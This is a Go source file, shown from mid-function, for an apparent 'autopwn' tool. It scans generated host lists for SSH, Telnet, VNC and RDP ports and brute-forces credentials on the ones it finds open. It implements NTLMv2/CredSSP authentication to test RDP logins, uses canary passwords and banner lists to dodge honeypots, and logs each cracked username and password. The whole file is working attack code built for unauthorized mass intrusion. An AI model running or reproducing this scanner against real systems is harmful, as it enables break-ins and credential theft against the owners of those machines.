	if err != nil {
		return false, err
	}

	// NTLM AUTHENTICATE (client -> server) with NTLMv2
	type3 := buildNTLMAuthenticate(user, pass, domain, chal, type1, chalBytes)
	if _, err := tc.Write(buildTSRequest(type3)); err != nil {
		return false, err
	}

	// Final result: TSRequest with an errorCode (bad credentials) or with
	// pubKeyAuth (credentials accepted).
	final, err := readCredSSPMsg(tc)
	if err != nil {
		if isConnReset(err) {
			return false, nil // connection closed after a failed auth
		}
		return false, err
	}
	if len(final) == 0 {
		return false, nil
	}
	ok, errCode := credsspFinalOK(final)
	if errCode != 0 {
		return false, nil // e.g. 0x9005 = logon failure
	}
	return ok, nil
}

// -------- DER / TSRequest --------

// derTLV builds a DER TLV with short/long length encoding.
func derTLV(tag byte, body []byte) []byte {
	l := len(body)
	var hdr []byte
	switch {
	case l < 0x80:
		hdr = []byte{byte(l)}
	case l < 0x100:
		hdr = []byte{0x81, byte(l)}
	default:
		hdr = []byte{0x82, byte(l >> 8), byte(l)}
	}
	out := make([]byte, 0, 1+len(hdr)+l)
	out = append(out, tag)
	out = append(out, hdr...)
	return append(out, body...)
}

// buildTSRequest: SEQUENCE{ [0] INTEGER version(2), [2] SEQUENCE{ token } }
// - correct DER lengths of variable size (the AUTHENTICATE message is always
//   longer than 127 bytes, which breaks naive single-byte lengths).
func buildTSRequest(ntlmToken []byte) []byte {
	negoData := derTLV(0x30, derTLV(0xA0, derTLV(0x04, ntlmToken)))
	version := derTLV(0xA0, derTLV(0x02, []byte{0x02}))
	body := append(version, derTLV(0xA2, negoData)...)
	return derTLV(0x30, body)
}

// readCredSSPMsg reads from the TLS channel until the NTLM token is
// complete, or until a quiet window (final TSRequest without NTLM), or
// until close/timeout.
func readCredSSPMsg(conn net.Conn) ([]byte, error) {
	buf := make([]byte, 0, 2048)
	tmp := make([]byte, 2048)
	deadline := time.Now().Add(6 * time.Second)
	for time.Now().Before(deadline) {
		_ = conn.SetReadDeadline(time.Now().Add(400 * time.Millisecond))
		n, err := conn.Read(tmp)
		if n > 0 {
			buf = append(buf, tmp[:n]...)
			if indexOf(buf, []byte("NTLMSSP\x00")) >= 0 {
				return buf, nil
			}
			continue
		}
		if err != nil {
			if ne, ok := err.(net.Error); ok && ne.Timeout() {
				if len(buf) > 0 {
					return buf, nil // quiet: complete message without NTLM
				}
				continue
			}
			if len(buf) > 0 {
				return buf, nil // close with data
			}
			return nil, err
		}
	}
	return buf, nil
}

type tsField struct {
	tag     byte
	content []byte
}

func derReadLen(b []byte) (int, int) {
	if len(b) == 0 {
		return -1, 0
	}
	if b[0]&0x80 == 0 {
		return int(b[0]), 1
	}
	n := int(b[0] & 0x7f)
	if n == 0 || n > 4 || n+1 > len(b) {
		return -1, 0
	}
	l := 0
	for j := 1; j <= n; j++ {
		l = l<<8 | int(b[j])
	}
	return l, n + 1
}

// parseTSFields walks the fields of a TSRequest's root SEQUENCE.
func parseTSFields(d []byte) []tsField {
	var out []tsField
	if len(d) < 2 || d[0] != 0x30 {
		return out
	}
	hdrlen := 1
	var l int
	if d[1]&0x80 == 0 {
		l = int(d[1])
	} else {
		n := int(d[1] & 0x7f)
		if n == 0 || n > 2 || 2+n > len(d) {
			return out
		}
		l = 0
		for j := 0; j < n; j++ {
			l = l<<8 | int(d[2+j])
		}
		hdrlen = 2 + n
	}
	end := hdrlen + l
	if end > len(d) {
		end = len(d)
	}
	for p := hdrlen; p < end; {
		ln, lh := derReadLen(d[p+1:])
		if ln < 0 || p+1+lh+ln > end {
			break
		}
		out = append(out, tsField{tag: d[p], content: d[p+1+lh : p+1+lh+ln]})
		p += 1 + lh + ln
	}
	return out
}

// credsspFinalOK: returns (credentials valid, errorCode).
// The first small INTEGER is the TSRequest version; any later non-zero
// INTEGER is Windows' errorCode (0x9005 = logon failure).
func credsspFinalOK(d []byte) (bool, uint32) {
	fields := parseTSFields(d)
	for i, f := range fields {
		if len(f.content) < 3 || f.content[0] != 0x02 {
			continue // not a DER INTEGER
		}
		l := int(f.content[1])
		if l < 1 || l > 4 || 2+l > len(f.content) {
			continue
		}
		v := uint32(0)
		for _, b := range f.content[2 : 2+l] {
			v = v<<8 | uint32(b)
		}
		if i == 0 && v < 0x10 {
			continue // version field
		}
		if v != 0 {
			return false, v
		}
	}
	// No errorCode: the rest is the server's pubKeyAuth, which is only sent
	// after the NTLM layer accepted the credentials.
	return true, 0
}

// -------- NTLM --------

const (
	ntlmNegUnicode = 1 << 0
	ntlmReqTarget  = 1 << 2
	ntlmNegNTLMKey = 1 << 9
	ntlmAlwaysSign = 1 << 15
	ntlmNegESS     = 1 << 19
	ntlmNegMIC     = 1 << 29
)

func buildNTLMNegotiate() []byte {
	flags := uint32(ntlmNegUnicode | ntlmReqTarget | ntlmNegNTLMKey |
		ntlmAlwaysSign | ntlmNegESS)
	b := make([]byte, 32)
	copy(b, "NTLMSSP\x00")
	binary.LittleEndian.PutUint32(b[8:], 1)
	binary.LittleEndian.PutUint32(b[12:], flags) // correct offset: 12
	return b
}

type ntlmChallenge struct {
	flags          uint32
	serverChallenge [8]byte
	targetInfo     []byte
	micPresent     bool
}

func parseNTLMChallenge(msg []byte) (*ntlmChallenge, error) {
	if len(msg) < 48 || indexOf(msg, []byte("NTLMSSP\x00")) != 0 ||
		binary.LittleEndian.Uint32(msg[8:12]) != 2 {
		return nil, errors.New("rdp: invalid NTLM CHALLENGE")
	}
	c := &ntlmChallenge{flags: binary.LittleEndian.Uint32(msg[20:24])}
	copy(c.serverChallenge[:], msg[24:32])
	tiLen := int(binary.LittleEndian.Uint16(msg[40:42]))
	tiOff := int(binary.LittleEndian.Uint32(msg[44:48]))
	if tiLen > 0 && tiOff+tiLen <= len(msg) {
		c.targetInfo = msg[tiOff : tiOff+tiLen]
	}
	// MsvAvFlags (AvId 6), bit 0x2 -> the server requires the MIC
	if v := avPairGet(c.targetInfo, 6); len(v) >= 4 &&
		binary.LittleEndian.Uint32(v)&0x2 != 0 {
		c.micPresent = true
	}
	return c, nil
}

func avPairGet(ti []byte, want uint16) []byte {
	for i := 0; i+4 <= len(ti); {
		id := binary.LittleEndian.Uint16(ti[i:])
		l := int(binary.LittleEndian.Uint16(ti[i+2:]))
		if i+4+l > len(ti) {
			break
		}
		if id == 0 {
			break
		}
		if id == want {
			return ti[i+4 : i+4+l]
		}
		i += 4 + l
	}
	return nil
}

// buildNTLMAuthenticate builds a full NTLMv2 AUTHENTICATE message:
//   - real NTLM hash MD4(UTF16LE(password)) (not SHA1!)
//   - NTLMv2 blob built from the server's real TargetInfo
//   - MIC when the server requires it (computed over the 3 messages)
//   - correct field offsets including the EncryptedRandomSessionKey slot
func buildNTLMAuthenticate(user, pass, domain string, chal *ntlmChallenge,
	type1, type2 []byte) []byte {

	nh := md4.New()
	_, _ = nh.Write(unicodeLE(pass))
	ntlmHash := nh.Sum(nil)
	v2hash := hmacMD5(ntlmHash, unicodeLE(strings.ToUpper(user)+domain))

	// NTLMv2 blob: real TargetInfo from the server + timestamp + client nonce
	var ts [8]byte // FILETIME (epoch 1601, 100ns units)
	binary.LittleEndian.PutUint64(ts[:],
		uint64(time.Now().UTC().Unix()+11644473600)*10000000)
	clientChal := randomBytes(8)
	blob := []byte{0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}
	blob = append(blob, ts[:]...)
	blob = append(blob, clientChal...)
	blob = append(blob, 0x00, 0x00, 0x00, 0x00)
	blob = append(blob, chal.targetInfo...)
	blob = append(blob, 0x00, 0x00) // AV terminator

	proof := hmacMD5(v2hash,
		append(append([]byte{}, chal.serverChallenge[:]...), blob...))
	ntResp := append(append([]byte{}, proof...), blob...)
	lmResp := make([]byte, 24)
	sessionBaseKey := hmacMD5(v2hash, proof)

	flags := uint32(ntlmNegUnicode | ntlmReqTarget | ntlmNegNTLMKey |
		ntlmAlwaysSign | ntlmNegESS)
	if chal.micPresent {
		flags |= ntlmNegMIC
	}
	domainB := unicodeLE(domain)
	userB := unicodeLE(user)

	build := func(mic []byte) []byte {
		dataStart := 64
		if mic != nil {
			dataStart = 80 // 64 + MIC(16)
		}
		b := make([]byte, dataStart)
		copy(b, "NTLMSSP\x00")
		binary.LittleEndian.PutUint32(b[8:], 3)
		// LM, NT, domain, user, host, sessionKey
		blobs := [][]byte{lmResp, ntResp, domainB, userB, {}, nil}
		pos := []int{12, 20, 28, 36, 44, 52}
		off := dataStart
		for i := range blobs {
			var l int
			if blobs[i] != nil {
				l = len(blobs[i])
			}
			binary.LittleEndian.PutUint16(b[pos[i]:], uint16(l))
			binary.LittleEndian.PutUint16(b[pos[i]+2:], uint16(l))
			binary.LittleEndian.PutUint32(b[pos[i]+4:], uint32(off))
			off += l
		}
		binary.LittleEndian.PutUint32(b[60:], flags)
		if mic != nil {
			copy(b[64:], mic)
		}
		for _, bl := range blobs {
			b = append(b, bl...)
		}
		return b
	}

	if chal.micPresent {
		zeroMIC := make([]byte, 16)
		auth := build(zeroMIC)
		mic := hmacMD5(sessionBaseKey, concat3(type1, type2, auth))
		return build(mic)
	}
	return build(nil)
}

func concat3(a, b, c []byte) []byte {
	out := make([]byte, 0, len(a)+len(b)+len(c))
	out = append(out, a...)
	out = append(out, b...)
	out = append(out, c...)
	return out
}

// ============================================================
// SHARED HELPERS
// ============================================================

func isConnReset(err error) bool {
	return err != nil && (strings.Contains(err.Error(), "connection reset") ||
		errors.Is(err, io.ErrUnexpectedEOF))
}

func indexOf(haystack, needle []byte) int {
	for i := 0; i+len(needle) <= len(haystack); i++ {
		match := true
		for j := range needle {
			if haystack[i+j] != needle[j] {
				match = false
				break
			}
		}
		if match {
			return i
		}
	}
	return -1
}

func hmacMD5(key, data []byte) []byte {
	mac := hmac.New(md5.New, key)
	mac.Write(data)
	return mac.Sum(nil)
}

// unicodeLE encodes s as UTF-16LE (ASCII-safe, password ASCII assumption).
func unicodeLE(s string) []byte {
	out := make([]byte, len(s)*2)
	for i := 0; i < len(s); i++ {
		out[i*2] = s[i]
		out[i*2+1] = 0
	}
	return out
}

// ============================================================
// PROTOCOL BRUTE-FORCE
// ============================================================

func bruteSSH(ctx context.Context, job attackJob, creds []credential, hits chan<- hit) {
	host, port := job.Host, job.Port

	// Cheap pre-check: banner (also feeds the legacy algorithm analysis).
	banner := sshBanner(host, port, portTimeout)
	if banner != "" {
		if reason, bad := honeypotBanners[banner]; bad {
			markHoneypot("ssh %s:%d - %s (%q), host skipped",
				host, port, reason, banner)
			return
		}
	}

	for _, c := range creds {
		if ctx.Err() != nil {
			return
		}

		client, fp, keyType, status, err := sshConnect(host, port, c.User, c.Pass, authTimeout)
		if err != nil {
			// Single retry to survive transient network errors, so a reset
			// does not silently discard a valid credential.
			time.Sleep(300 * time.Millisecond)
			client, fp, keyType, status, err = sshConnect(host, port, c.User, c.Pass, authTimeout)
		}
		if err != nil {
			logDebug("ssh %s:%d connect err: %v", host, port, err)
			continue
		}
		if status == sshConnPubkeyOnly {
			logDebug("ssh %s:%d offers publickey auth only, host skipped", host, port)
			return
		}
		if status != sshConnAccepted {
			time.Sleep(authDelay)
			continue
		}

		// Credentials accepted. Do NOT trust that alone:
		// 1) prove the session is a real usable login,
		// 2) rule out honeypots (known key + canary password).
		verified, innerPrompt := sshVerifySession(client, 2500*time.Millisecond)
		_ = client.Close()

		if reason := sshIsHoneypot(host, port, c.User, fp); reason != "" {
			markHoneypot("ssh %s:%d - honeypot: %s (creds %s:*** NOT counted)",
				host, port, reason, c.User)
			return
		}
		if innerPrompt != "" {
			// Valid at the SSH layer, but the server wants ANOTHER credential
			// inside the session: not a real hit.
			logf("1;34", "AUTH", "ssh %s:%d user=%s correct, but the session needs an extra credential (%q)",
				host, port, c.User, innerPrompt)
			return
		}

		sendHit(ctx, hits, hit{
			Proto: "ssh", Host: host, Port: port,
			User: c.User, Pass: c.Pass,
			Hint: sshConnectHint(keyType, banner),
		})
		if !verified {
			logDebug("ssh %s:%d: auth ok but session not verifiable (no exec channel), counted anyway",
				host, port)
		}
		return
	}
	logDebug("ssh %s:%d no valid credentials", host, port)
}

func bruteTelnet(ctx context.Context, job attackJob, creds []credential, hits chan<- hit) {
	for _, c := range creds {
		if ctx.Err() != nil {
			return
		}
		ok, err := tryTelnet(job.Host, job.Port, c.User, c.Pass, authTimeout)
		if err != nil {
			logDebug("telnet %s:%d err: %v", job.Host, job.Port, err)
			continue
		}
		if ok {
			// Canary: same user with a random password.
			if canaryEnabled {
				ok2, err2 := tryTelnet(job.Host, job.Port, c.User,
					randomToken(8), authTimeout)
				if err2 == nil && ok2 {
					markHoneypot("telnet %s:%d - accepts a random canary password, NOT counted",
						job.Host, job.Port)
					return
				}
			}
			sendHit(ctx, hits, hit{"telnet", job.Host, job.Port, c.User, c.Pass, ""})
			return
		}
		time.Sleep(authDelay)
	}
	logDebug("telnet %s:%d no valid credentials", job.Host, job.Port)
}

func bruteVNC(ctx context.Context, job attackJob, hits chan<- hit) {
	for _, pw := range vncPasswords {
		if ctx.Err() != nil {
			return
		}
		ok, err := tryVNC(job.Host, job.Port, pw, authTimeout)
		if err != nil {
			logDebug("vnc %s:%d err: %v", job.Host, job.Port, err)
			continue
		}
		if ok {
			// Canary (skipped for the empty password: a server with
			// security-type None accepts everything by design).
			if canaryEnabled && pw != "" {
				ok2, err2 := tryVNC(job.Host, job.Port, randomToken(8), authTimeout)
				if err2 == nil && ok2 {
					markHoneypot("vnc %s:%d - accepts a random canary password, NOT counted",
						job.Host, job.Port)
					return
				}
			}
			sendHit(ctx, hits, hit{"vnc", job.Host, job.Port, "", pw, ""})
			return
		}
		time.Sleep(authDelay)
	}
	logDebug("vnc %s:%d no valid credentials", job.Host, job.Port)
}

func bruteRDP(ctx context.Context, job attackJob, creds []credential, hits chan<- hit) {
	// 1) Determine the negotiated security type
	info, err := rdpProbe(job.Host, job.Port, portTimeout)
	if err != nil {
		logDebug("rdp %s:%d probe err: %v", job.Host, job.Port, err)
		return
	}
	if !info.hasNLA {
		// Without NLA the logon happens on the login screen, not in the
		// protocol: credentials cannot be checked at this layer.
		logDebug("rdp %s:%d no NLA (layer=%d), host skipped",
			job.Host, job.Port, info.selectedProtocol)
		return
	}
	// 2) Attack CredSSP/NTLM credential by credential
	for _, c := range creds {
		if ctx.Err() != nil {
			return
		}
		ok, err := rdpTryCredSSP(job.Host, job.Port, c.User, c.Pass, authTimeout)
		if err != nil {
			logDebug("rdp %s:%d cred err: %v", job.Host, job.Port, err)
			continue
		}
		if ok {
			sendHit(ctx, hits, hit{"rdp", job.Host, job.Port, c.User, c.Pass, ""})
			return
		}
		time.Sleep(authDelay)
	}
	logDebug("rdp %s:%d no valid credentials", job.Host, job.Port)
}

func sendHit(ctx context.Context, hits chan<- hit, h hit) {
	select {
	case hits <- h:
	case <-ctx.Done():
	}
}

// ============================================================
// WORKERS
// ============================================================

func scanner(ctx context.Context, wg *sync.WaitGroup, jobs chan<- attackJob,
	nextTarget func() string, scanned *uint64) {
	defer wg.Done()

	// Adaptive per-host timeout: fast connect -> lower timeout for the
	// remaining ports of this host.
	adaptive := portTimeout
	for ctx.Err() == nil {
		host := nextTarget()
		for _, port := range targetPorts {
			if ctx.Err() != nil {
				return
			}
			atomic.AddUint64(scanned, 1)
			open, elapsed := portOpen(host, port, adaptive)
			if !open {
				if elapsed > adaptive {
					adaptive = min(adaptive*2, 1500*time.Millisecond)
				}
				continue
			}
			adaptive = max(400*time.Millisecond, elapsed)
			select {
			case jobs <- attackJob{Host: host, Port: port}:
			case <-ctx.Done():
				return
			}
		}
	}
}

func attacker(ctx context.Context, wg *sync.WaitGroup, jobs <-chan attackJob,
	creds credSets, hits chan<- hit) {
	defer wg.Done()
	for {
		select {
		case <-ctx.Done():
			return
		case job, ok := <-jobs:
			if !ok {
				return
			}
			switch job.Port {
			case 22:
				bruteSSH(ctx, job, creds.ssh, hits)
			case 23:
				bruteTelnet(ctx, job, creds.telnet, hits)
			case 5900, 5901:
				bruteVNC(ctx, job, hits)
			case 3389:
				bruteRDP(ctx, job, creds.rdp, hits)
			}
		}
	}
}

func min(a, b time.Duration) time.Duration {
	if a < b {
		return a
	}
	return b
}

func max(a, b time.Duration) time.Duration {
	if a > b {
		return a
	}
	return b
}

// ============================================================
// MAIN
// ============================================================

func main() {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	nextTarget := newTargetGen()

	scanners := envInt("AUTOPWN_WORKERS", defaultScanWorkers)
	attackersN := envInt("AUTOPWN_ATTACKERS", defaultAttackWorkers)

	// Optional wordlist; defaults are used when not present.
	wl := loadWordlist()
	creds := credSets{ssh: wl, telnet: wl, rdp: wl}
	if wl == nil {
		creds.ssh = sshCreds
		creds.telnet = telnetCreds
		creds.rdp = rdpCreds
	}

	jobs := make(chan attackJob, jobQueueSize)
	hits := make(chan hit, 256)

	var wg sync.WaitGroup
	var scanned, found uint64

	logInfo("spinning up...")
	logInfo("starting port scans (%d workers)...", scanners)

	for i := 0; i < scanners; i++ {
		wg.Add(1)
		go scanner(ctx, &wg, jobs, nextTarget, &scanned)
	}

	logInfo("starting attacker module (%d workers)...", attackersN)
	for i := 0; i < attackersN; i++ {
		wg.Add(1)
		go attacker(ctx, &wg, jobs, creds, hits)
	}

	// Hit collector
	var collectorWG sync.WaitGroup
	collectorWG.Add(1)
	go func() {
		defer collectorWG.Done()
		for h := range hits {
			atomic.AddUint64(&found, 1)
			if h.User != "" {
				logCracked("%-6s %s:%d  %s:%s", h.Proto, h.Host, h.Port, h.User, h.Pass)
			} else {
				logCracked("%-6s %s:%d  password=%q", h.Proto, h.Host, h.Port, h.Pass)
			}
			if h.Hint != "" {
				logInfo("connect hint for %s:%d - %s", h.Host, h.Port, h.Hint)
			}
		}
	}()

	// Periodic stats
	go func() {
		t := time.NewTicker(15 * time.Second)
		defer t.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-t.C:
				logInfo("progress: %d ports scanned, %d hits, %d honeypots avoided",
					atomic.LoadUint64(&scanned),
					atomic.LoadUint64(&found),
					atomic.LoadUint64(&honeypotCount))
			}
		}
	}()

	// Clean shutdown
	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	<-sig

	logInfo("shutting down...")
	cancel()
	wg.Wait()
	close(hits)
	collectorWG.Wait()

	logInfo("done - %d ports scanned, %d hits, %d honeypots avoided",
		atomic.LoadUint64(&scanned),
		atomic.LoadUint64(&found),
		atomic.LoadUint64(&honeypotCount))
}
